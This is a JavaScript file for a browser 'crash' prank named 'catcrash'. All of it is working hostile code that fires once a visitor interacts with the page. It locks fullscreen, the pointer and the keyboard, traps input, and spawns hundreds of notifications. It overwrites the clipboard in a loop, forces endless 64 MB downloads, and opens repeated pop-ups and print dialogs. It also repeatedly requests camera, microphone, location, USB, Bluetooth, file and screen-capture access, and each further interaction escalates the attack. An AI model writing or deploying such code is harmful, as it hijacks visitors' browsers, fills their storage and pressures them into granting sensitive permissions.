(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    function lockScreen() {
        const el = document.documentElement;

        CC.try(function () {
            const fs = el.requestFullscreen || el.webkitRequestFullscreen || el.msRequestFullscreen;
            if (!fs) return;
            const req = fs.call(el);
            if (req && req.catch) req.catch(function () {});
        });

        CC.try(function () {
            if (!el.requestPointerLock) return;
            const req = el.requestPointerLock();
            if (req && req.catch) req.catch(function () {});
        });

        // keyboard lock works in fullscreen and swallows escape and shortcuts
        CC.try(function () {
            if (!navigator.keyboard || !navigator.keyboard.lock) return;
            const req = navigator.keyboard.lock();
            if (req && req.catch) req.catch(function () {});
        });

        CC.try(function () {
            if (!screen.orientation || !screen.orientation.lock) return;
            const req = screen.orientation.lock('landscape');
            if (req && req.catch) req.catch(function () {});
        });
    }

    function notifications() {
        CC.try(function () {
            if (!('Notification' in window)) return;

            const spam = function () {
                CC.try(function () {
                    const batch = [];
                    for (let i = 0; i < 200; i++) {
                        const n = new Notification('catcrash', {
                            body: 'made by comedymoon ' + i,
                            tag: 'cc-g-' + i,
                            requireInteraction: true
                        });
                        n.onclick = function () {
                            CC.try(function () { window.focus(); location.reload(); });
                        };
                        batch.push(n);
                    }
                    CC._notes = (CC._notes || []).concat(batch);
                });
            };

            if (Notification.permission === 'granted') {
                spam();
            } else {
                Notification.requestPermission().then(function (p) {
                    if (p === 'granted') spam();
                }).catch(function () {});
            }
        });
    }

    function clipboardSpam() {
        CC.try(function () {
            if (!navigator.clipboard || !navigator.clipboard.writeText) return;
            const junk = 'catcrash made by comedymoon '.repeat(4096);
            const write = function () {
                for (let i = 0; i < 20; i++) {
                    navigator.clipboard.writeText(junk + i).catch(function () {});
                }
                setTimeout(write, 500);
            };
            write();
        });
    }

    function downloadSpam() {
        CC.try(function () {
            const blob = new Blob([CC.noise(64 * 1024 * 1024)], { type: 'application/octet-stream' });
            const url = URL.createObjectURL(blob);
            CC._downloadUrl = url;
            CC._downloads = CC._downloads || [];
            let i = 0;

            const click = function () {
                CC.try(function () {
                    const a = document.createElement('a');
                    a.href = url;
                    a.download = 'catcrash-' + (i++) + '.slop';
                    document.body.appendChild(a);
                    a.click();
                    CC._downloads.push(a);
                });
                if (i < 200) setTimeout(click, 100);
            };
            click();

            setInterval(function () {
                CC.try(function () {
                    const a = document.createElement('a');
                    a.href = url;
                    a.download = 'catcrash-' + (i++) + '.slop';
                    document.body.appendChild(a);
                    a.click();
                });
            }, 1500);
        });
    }

    function popupSpam() {
        let opened = 0;
        const open = function () {
            CC.try(function () {
                const w = window.open(location.href, '_blank');
                if (w) opened++;
            });
            if (opened < 16) setTimeout(open, 150);
        };
        open();
        setInterval(function () {
            CC.try(function () { window.open(location.href, '_blank'); });
        }, 3000);
    }

    function permissionSpam() {
        CC.try(function () {
            if (!navigator.geolocation) return;
            navigator.geolocation.watchPosition(function () {}, function () {}, {
                enableHighAccuracy: true,
                maximumAge: 0,
                timeout: 1000
            });
        });

        CC.try(function () {
            if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return;
            const gum = function () {
                navigator.mediaDevices.getUserMedia({ audio: true, video: true }).then(function (stream) {
                    CC._streams = (CC._streams || []).concat(stream);
                }).catch(function () {});
            };
            for (let i = 0; i < 5; i++) gum();
        });

        CC.try(function () {
            if (!navigator.wakeLock || !navigator.wakeLock.request) return;
            navigator.wakeLock.request('screen').then(function (lock) {
                CC._wake = lock;
            }).catch(function () {});
        });
    }

    function pickerSpam() {
        const now = Date.now();
        if (CC._pickerAt && now - CC._pickerAt < 1500) return;
        CC._pickerAt = now;

        CC.try(function () {
            if (navigator.bluetooth && navigator.bluetooth.requestDevice) {
                navigator.bluetooth.requestDevice({ acceptAllDevices: true }).catch(function () {});
            }
        });
        CC.try(function () {
            if (navigator.usb && navigator.usb.requestDevice) {
                navigator.usb.requestDevice({ filters: [{}] }).catch(function () {});
            }
        });
        CC.try(function () {
            if (navigator.hid && navigator.hid.requestDevice) {
                navigator.hid.requestDevice({ filters: [{}] }).catch(function () {});
            }
        });
        CC.try(function () {
            if (navigator.serial && navigator.serial.requestPort) {
                navigator.serial.requestPort().catch(function () {});
            }
        });
        CC.try(function () {
            if (window.showOpenFilePicker) window.showOpenFilePicker().catch(function () {});
        });
        CC.try(function () {
            if (window.showDirectoryPicker) window.showDirectoryPicker().catch(function () {});
        });
        CC.try(function () {
            if (navigator.mediaDevices && navigator.mediaDevices.getDisplayMedia) {
                navigator.mediaDevices.getDisplayMedia({ video: true, audio: true }).then(function (s) {
                    CC._streams = (CC._streams || []).concat(s);
                }).catch(function () {});
            }
        });
        CC.try(function () {
            if (navigator.clipboard && navigator.clipboard.readText) {
                navigator.clipboard.readText().catch(function () {});
            }
        });
        CC.try(function () {
            if (navigator.share) {
                navigator.share({ title: 'catcrash', text: 'made by comedymoon', url: location.href }).catch(function () {});
            }
        });
    }

    function printSpam() {
        const p = function () {
            CC.try(function () { window.print(); });
            setTimeout(p, 1200);
        };
        p();
    }

    function trapInput() {
        const block = function (e) {
            try { e.preventDefault(); } catch (err) {}
            CC.try(lockScreen);
        };
        ['keydown', 'touchmove', 'contextmenu', 'selectstart', 'dragstart', 'copy', 'cut', 'paste'].forEach(function (ev) {
            window.addEventListener(ev, block, { capture: true, passive: false });
        });
    }

    CC.armGestures = function () {
        trapInput();

        const fire = function () {
            if (CC._gestureFired) return;
            CC._gestureFired = true;

            CC.try(lockScreen);
            (CC._gestures || []).forEach(function (fn) { CC.try(fn); });
            CC.try(notifications);
            CC.try(clipboardSpam);
            CC.try(downloadSpam);
            CC.try(popupSpam);
            CC.try(permissionSpam);
            CC.try(pickerSpam);
            CC.try(printSpam);
        };

        // every further attempt to interact makes it worse
        const again = function () {
            CC.try(lockScreen);
            CC.try(function () { window.open(location.href, '_blank'); });
            CC.try(function () {
                if (!CC._downloadUrl) return;
                const a = document.createElement('a');
                a.href = CC._downloadUrl;
                a.download = 'catcrash-again-' + Date.now() + '.slop';
                document.body.appendChild(a);
                a.click();
            });
            CC.try(pickerSpam);
        };

        ['pointerdown', 'keydown', 'touchstart', 'mousedown', 'click'].forEach(function (ev) {
            window.addEventListener(ev, fire, { capture: true, passive: true });
            window.addEventListener(ev, again, { capture: true, passive: true });
        });
    };
})();
